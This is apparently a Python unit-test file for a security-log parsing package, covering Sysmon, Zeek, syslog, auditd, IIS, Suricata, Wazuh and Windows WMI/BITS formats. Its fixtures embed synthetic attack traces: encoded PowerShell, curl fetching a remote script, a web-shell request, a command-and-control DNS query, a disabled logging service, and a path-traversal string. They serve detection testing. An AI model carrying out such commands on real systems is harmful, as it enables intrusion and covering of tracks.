"""Tests for multi-source log parsers and file-grouped index loader."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from submission_agent.parsers import iter_normalized_events, load_events_by_ids
from submission_agent.parsers.index_loader import resolve_data_path


class TestParsers(unittest.TestCase):
    def test_grouped_loading_all_formats(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            host_dir = data_dir / "WKS-01.example.local"
            net_dir = data_dir / "SENSOR-NET-01"
            bh_dir = data_dir / "LNX-01.example.local" / "bash_history"
            host_dir.mkdir(parents=True)
            net_dir.mkdir(parents=True)
            bh_dir.mkdir(parents=True)

            # 1. eCAR JSONL
            (host_dir / "ecar.json").write_text(
                json.dumps(
                    {
                        "timestamp_ms": 1703862000045,
                        "hostname": "WKS-01",
                        "object": "PROCESS",
                        "action": "CREATE",
                        "pid": 1234,
                        "ppid": 100,
                        "principal": "alice",
                        "properties": {
                            "command_line": "powershell.exe -enc SQBFAFgA",
                            "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                            "parent_image_path": "C:\\Windows\\System32\\cmd.exe",
                        },
                    }
                )
                + "\n",
                encoding="utf-8",
            )

            # 2. Sysmon XML (two events)
            (host_dir / "windows_event_sysmon.xml").write_text(
                """<Events>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <EventID>1</EventID>
    <TimeCreated SystemTime="2023-12-29T15:00:00.1234567Z"/>
    <Computer>WKS-01.example.local</Computer>
  </System>
  <EventData>
    <Data Name="ProcessId">1234</Data>
    <Data Name="ParentProcessId">100</Data>
    <Data Name="Image">C:\\Windows\\System32\\powershell.exe</Data>
    <Data Name="CommandLine">powershell.exe -enc SQBFAFgA &amp;&amp; whoami</Data>
    <Data Name="User">EXAMPLE\\alice</Data>
  </EventData>
</Event>
</Events>""",
                encoding="utf-8",
            )

            # 3. Zeek DNS JSONL
            (net_dir / "dns.json").write_text(
                json.dumps(
                    {
                        "ts": 1703862001.5,
                        "uid": "C1234567890",
                        "id.orig_h": "10.0.0.10",
                        "id.orig_p": 55555,
                        "id.resp_h": "10.0.0.2",
                        "id.resp_p": 53,
                        "query": "c2.evil.test",
                    }
                )
                + "\n",
                encoding="utf-8",
            )

            # 4. Syslog RFC5424
            (data_dir / "LNX-01.example.local" / "syslog.log").write_text(
                "<78>1 2023-12-29T15:00:02.000000Z LNX-01 sudo 555 - - alice : COMMAND=/bin/sh\n",
                encoding="utf-8",
            )

            # 5. Web access log
            (host_dir / "web_access.log").write_text(
                '10.1.2.3 - - [29/Dec/2023:15:00:03 +0000] "POST /shell.php HTTP/1.1" 200 512 "-" "curl/8.0"\n',
                encoding="utf-8",
            )

            # 6. Multi-line bash history
            (bh_dir / "alice.bash_history").write_text(
                "#1703862010\necho line1 \\\nline2\n#1703862020\nuname -a\n",
                encoding="utf-8",
            )

            index = {
                "pr-ecar": {"filepath": "data/WKS-01.example.local/ecar.json", "linenumber": 1},
                "pr-sysmon": {"filepath": "data/WKS-01.example.local/windows_event_sysmon.xml", "linenumber": 1},
                "pr-dns": {"filepath": "data/SENSOR-NET-01/dns.json", "linenumber": 1},
                "pr-syslog": {"filepath": "data/LNX-01.example.local/syslog.log", "linenumber": 1},
                "pr-web": {"filepath": "data/WKS-01.example.local/web_access.log", "linenumber": 1},
                "pr-bash-1": {"filepath": "data/LNX-01.example.local/bash_history/alice.bash_history", "linenumber": 1},
                "pr-bash-2": {"filepath": "data/LNX-01.example.local/bash_history/alice.bash_history", "linenumber": 2},
            }
            index_path = root / "Label_Index.json"
            index_path.write_text(json.dumps(index), encoding="utf-8")

            events = {e.physical_id: e for e in iter_normalized_events(index_path, data_dir)}
            self.assertEqual(len(events), 7)

            self.assertEqual(events["pr-ecar"].source_type, "ecar")
            self.assertEqual(events["pr-ecar"].host, "wks-01")
            self.assertEqual(events["pr-ecar"].pid, "1234")
            self.assertAlmostEqual(events["pr-ecar"].timestamp or 0, 1703862000.045, places=2)

            self.assertEqual(events["pr-sysmon"].source_type, "sysmon")
            self.assertEqual(events["pr-sysmon"].event_type, "Sysmon:1")
            self.assertIn("&& whoami", events["pr-sysmon"].command_line)

            self.assertEqual(events["pr-dns"].source_type, "zeek_dns")
            self.assertEqual(events["pr-dns"].domain, "c2.evil.test")
            self.assertEqual(events["pr-dns"].uid, "C1234567890")

            self.assertEqual(events["pr-syslog"].source_type, "syslog")
            self.assertEqual(events["pr-syslog"].pid, "555")

            self.assertEqual(events["pr-web"].source_type, "web_access")
            self.assertEqual(events["pr-web"].url, "/shell.php")
            self.assertEqual(events["pr-web"].src_ip, "10.1.2.3")

            self.assertEqual(events["pr-bash-1"].source_type, "bash_history")
            self.assertEqual(events["pr-bash-1"].user, "alice")
            self.assertIn("line2", events["pr-bash-1"].command_line)
            self.assertEqual(events["pr-bash-2"].command_line, "uname -a")

            # Targeted subset hydration
            subset = load_events_by_ids(index_path, data_dir, {"pr-dns", "pr-bash-2"})
            self.assertEqual(set(subset.keys()), {"pr-dns", "pr-bash-2"})

    def test_rejects_path_traversal(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            data_dir = Path(tmp) / "data"
            data_dir.mkdir()
            with self.assertRaises(ValueError):
                resolve_data_path("data/../../etc/passwd", data_dir)

    def test_malformed_jsonl_fallback_and_oob_line_error(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            host_dir = data_dir / "H1"
            host_dir.mkdir(parents=True)
            (host_dir / "ecar.json").write_text("{broken json\n", encoding="utf-8")

            idx_ok = root / "Label_Index.json"
            idx_ok.write_text(
                json.dumps({"pr-bad-line": {"filepath": "data/H1/ecar.json", "linenumber": 1}}),
                encoding="utf-8",
            )
            events = list(iter_normalized_events(idx_ok, data_dir))
            self.assertEqual(len(events), 1)
            self.assertEqual(events[0].physical_id, "pr-bad-line")

            idx_oob = root / "Label_Index_oob.json"
            idx_oob.write_text(
                json.dumps(
                    {
                        "pr-ok": {"filepath": "data/H1/ecar.json", "linenumber": 1},
                        "pr-oob": {"filepath": "data/H1/ecar.json", "linenumber": 5},
                    }
                ),
                encoding="utf-8",
            )
            oob_events = list(iter_normalized_events(idx_oob, data_dir))
            self.assertEqual([e.physical_id for e in oob_events], ["pr-ok"])

    def test_rfc5424_structured_data_and_rfc3164_year_inference(self) -> None:
        from datetime import UTC, datetime

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "scenario_no_year"
            data_dir = root / "data"
            hdir = data_dir / "LNX-01.example.local"
            hdir.mkdir(parents=True)
            (hdir / "ecar.json").write_text(
                json.dumps(
                    {
                        "timestamp_ms": 1768000000000,
                        "hostname": "LNX-01",
                        "object": "PROCESS",
                        "action": "CREATE",
                        "pid": 100,
                        "properties": {"image_path": "/bin/id", "command_line": "id"},
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (hdir / "syslog.log").write_text(
                '<86>1 2026-01-10T00:00:05Z LNX-01 sshd 777 ID47 [exampleSDID@32473 iut="3" eventSource="App"] Accepted publickey for bob from 198.51.100.9 port 44444 ssh2\n'
                "Jan 10 00:00:06 LNX-01 sudo[778]: bob : USER=root ; COMMAND=/bin/systemctl stop rsyslog\n",
                encoding="utf-8",
            )
            idx = {
                "p-ecar": {"filepath": "data/LNX-01.example.local/ecar.json", "linenumber": 1},
                "p-5424": {"filepath": "data/LNX-01.example.local/syslog.log", "linenumber": 1},
                "p-3164": {"filepath": "data/LNX-01.example.local/syslog.log", "linenumber": 2},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")
            events = {e.physical_id: e for e in iter_normalized_events(idx_path, data_dir)}
            self.assertEqual(events["p-5424"].user, "bob")
            self.assertEqual(events["p-5424"].src_ip, "198.51.100.9")
            self.assertEqual(events["p-5424"].extra.get("auth_outcome"), "accepted")
            self.assertEqual(events["p-3164"].command_line, "/bin/systemctl stop rsyslog")
            self.assertIsNotNone(events["p-3164"].timestamp)
            yr = datetime.fromtimestamp(events["p-3164"].timestamp or 0.0, tz=UTC).year
            self.assertEqual(yr, 2026)

    def test_heterogeneous_auditd_iis_suricata_wazuh_winxml(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            lnx = data_dir / "LNX-02"
            win = data_dir / "WIN-02"
            net = data_dir / "IDS-01"
            for d in (lnx, win, net):
                d.mkdir(parents=True)

            hex_cmd = "6375726c002d7300687474703a2f2f3139382e35312e3130302e352f702e7368"
            (lnx / "audit.log").write_text(
                f'type=SYSCALL msg=audit(1704100001.100:42): arch=c000003e syscall=59 success=yes ppid=100 pid=200 uid=0 exe="/usr/bin/curl"\n'
                f'type=EXECVE msg=audit(1704100001.100:42): argc=3 a0="curl" a1="-s" a2="http://198.51.100.5/p.sh"\n'
                f'type=PROCTITLE msg=audit(1704100001.100:42): proctitle={hex_cmd}\n',
                encoding="utf-8",
            )
            (win / "iis.log").write_text(
                "#Fields: date time cs-method cs-uri-stem sc-status c-ip cs(User-Agent)\n"
                "2024-01-01 10:00:05 POST /cmd.aspx 200 203.0.113.99 curl/8.0\n",
                encoding="utf-8",
            )
            (net / "fast.log").write_text(
                "01/01/2024-10:00:06.123456  [**] [1:2024001:1] ET MALWARE Test Beacon [**] [Classification: A Network Trojan] [Priority: 1] {TCP} 10.0.0.5:50000 -> 198.51.100.5:443\n",
                encoding="utf-8",
            )
            (lnx / "alerts.log").write_text(
                json.dumps(
                    {
                        "timestamp": "2024-01-01T10:00:07.000+0000",
                        "agent": {"name": "LNX-02"},
                        "rule": {"id": "5501", "level": 10, "description": "PAM session opened"},
                        "data": {"srcip": "198.51.100.5", "dstuser": "root"},
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (win / "wmi_bits.xml").write_text(
                "<Events>\n"
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                '<System><Provider Name="Microsoft-Windows-WMI-Activity"/><EventID>5861</EventID>'
                '<TimeCreated SystemTime="2024-01-01T10:00:08Z"/><Execution ProcessID="888"/>'
                '<Computer>WIN-02</Computer></System>'
                '<UserData><Operation_ESStoConsumerBinding><Consumer>CommandLineEventConsumer.Name="Updater"</Consumer>'
                '<PossibleCause>powershell -nop -w hidden</PossibleCause></Operation_ESStoConsumerBinding></UserData></Event>\n'
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                '<System><Provider Name="Microsoft-Windows-Bits-Client"/><EventID>59</EventID>'
                '<TimeCreated SystemTime="2024-01-01T10:00:09Z"/><Execution ProcessID="999"/>'
                '<Computer>WIN-02</Computer></System>'
                '<EventData><Data Name="url">http://198.51.100.5/stage.bin</Data></EventData></Event>\n'
                "</Events>\n",
                encoding="utf-8",
            )
            idx = {
                "a1": {"filepath": "data/LNX-02/audit.log", "linenumber": 1},
                "a2": {"filepath": "data/LNX-02/audit.log", "linenumber": 2},
                "a3": {"filepath": "data/LNX-02/audit.log", "linenumber": 3},
                "w1": {"filepath": "data/WIN-02/iis.log", "linenumber": 2},
                "s1": {"filepath": "data/IDS-01/fast.log", "linenumber": 1},
                "z1": {"filepath": "data/LNX-02/alerts.log", "linenumber": 1},
                "x1": {"filepath": "data/WIN-02/wmi_bits.xml", "linenumber": 1},
                "x2": {"filepath": "data/WIN-02/wmi_bits.xml", "linenumber": 2},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            events = {e.physical_id: e for e in iter_normalized_events(idx_path, data_dir)}
            self.assertEqual(set(events), set(idx))
            self.assertEqual(events["a1"].source_type, "auditd")
            self.assertIn("http://198.51.100.5/p.sh", events["a1"].command_line)
            self.assertIn("http://198.51.100.5/p.sh", events["a3"].command_line)
            self.assertEqual(events["w1"].source_type, "web_access")
            self.assertEqual(events["w1"].url, "/cmd.aspx")
            self.assertEqual(events["w1"].src_ip, "203.0.113.99")
            self.assertEqual(events["s1"].source_type, "ids_alert")
            self.assertEqual(events["s1"].dst_ip, "198.51.100.5")
            self.assertEqual(events["z1"].source_type, "ids_alert")
            self.assertEqual(events["z1"].src_ip, "198.51.100.5")
            self.assertEqual(events["x1"].event_type, "WinWMI:5861")
            self.assertEqual(events["x1"].extra.get("exec_pid"), "888")
            self.assertEqual(events["x2"].event_type, "WinBits:59")
            self.assertIn("198.51.100.5/stage.bin", events["x2"].url)


if __name__ == "__main__":
    unittest.main()
